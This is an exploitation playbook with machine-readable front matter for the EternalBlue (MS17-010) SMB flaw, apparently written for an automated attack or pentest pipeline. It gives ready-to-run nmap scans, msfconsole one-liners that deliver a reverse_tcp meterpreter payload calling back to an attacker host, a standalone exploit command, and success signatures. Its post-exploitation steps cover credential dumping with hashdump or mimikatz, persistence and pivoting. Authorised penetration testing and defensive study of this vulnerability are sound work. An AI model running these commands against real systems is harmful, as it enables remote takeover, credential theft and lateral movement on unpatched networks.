---
service: "smb"
attack_type: "remote_code_execution"
success_rate: 0.85
tools: ["msfconsole", "nmap"]
ports: [445]
prerequisites: ["SMB port 445 open", "Windows 7/Server 2008", "No MS17-010 patch"]
exploit_template: "msfconsole -x 'use exploit/windows/smb/ms17_010_eternalblue; set RHOST {target_ip}; run'"
validation_signature: "Meterpreter session [0-9]+ opened"
mitigation: "Install MS17-010 security update"
cve_ids: ["CVE-2017-0144", "CVE-2017-0145", "CVE-2017-0146", "CVE-2017-0147", "CVE-2017-0148"]
ms_bulletin: "MS17-010"
---

# EternalBlue (MS17-010) Exploitation Playbook

This playbook covers exploitation of the EternalBlue vulnerability in Windows SMB.
Leaked from NSA's Equation Group by Shadow Brokers in April 2017.

## Overview

EternalBlue exploits a critical vulnerability in SMBv1 that allows remote code
execution with SYSTEM privileges. It affects Windows Vista through Windows 10
and Windows Server 2008 through 2016.

## Affected Systems

- Windows XP (with SMBv1)
- Windows Vista
- Windows 7
- Windows 8/8.1
- Windows 10 (prior to patch)
- Windows Server 2003
- Windows Server 2008/2008 R2
- Windows Server 2012/2012 R2
- Windows Server 2016

## Step 1: Scan for SMB

Command: `nmap -p 445 --script smb-protocols {target_ip}`

Expected output:
```
445/tcp open  microsoft-ds
| smb-protocols:
|   dialects:
|     NT LM 0.12 (SMBv1)
```

## Step 2: Check vulnerability

Command: `nmap --script smb-vuln-ms17-010 {target_ip}`

Expected output:
```
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
```

Alternative with Metasploit auxiliary scanner:

```
msfconsole -q -x "use auxiliary/scanner/smb/smb_ms17_010; set RHOSTS {target_ip}; run"
```

## Step 3: Exploit

### Using Metasploit

For x64 targets:

```bash
msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS {target_ip}; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST {lhost}; run"
```

For x86 targets:

```bash
msfconsole -q -x "use exploit/windows/smb/ms17_010_eternalblue; set RHOSTS {target_ip}; set PAYLOAD windows/meterpreter/reverse_tcp; set LHOST {lhost}; run"
```

### Using standalone exploit

```bash
python eternalblue_exploit.py {target_ip} shellcode.bin
```

## Validation

Success signatures:
- "Meterpreter session [0-9]+ opened"
- "WIN" prompt after shell
- NT AUTHORITY\SYSTEM in whoami output

## Failure Modes

1. **SMBv1 disabled**: Target has disabled SMBv1
2. **Patched system**: MS17-010 patch installed
3. **Wrong architecture**: Payload architecture mismatch (x86 vs x64)
4. **Named pipe issues**: Some pipes may be unavailable
5. **Firewall**: Port 445 blocked

## Post-Exploitation

Once SYSTEM shell obtained:
1. Dump credentials: `hashdump` or `mimikatz`
2. Establish persistence
3. Pivot to other hosts

## References

- https://www.rapid7.com/db/modules/exploit/windows/smb/ms17_010_eternalblue
- https://docs.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010
- CVE-2017-0144 through CVE-2017-0148
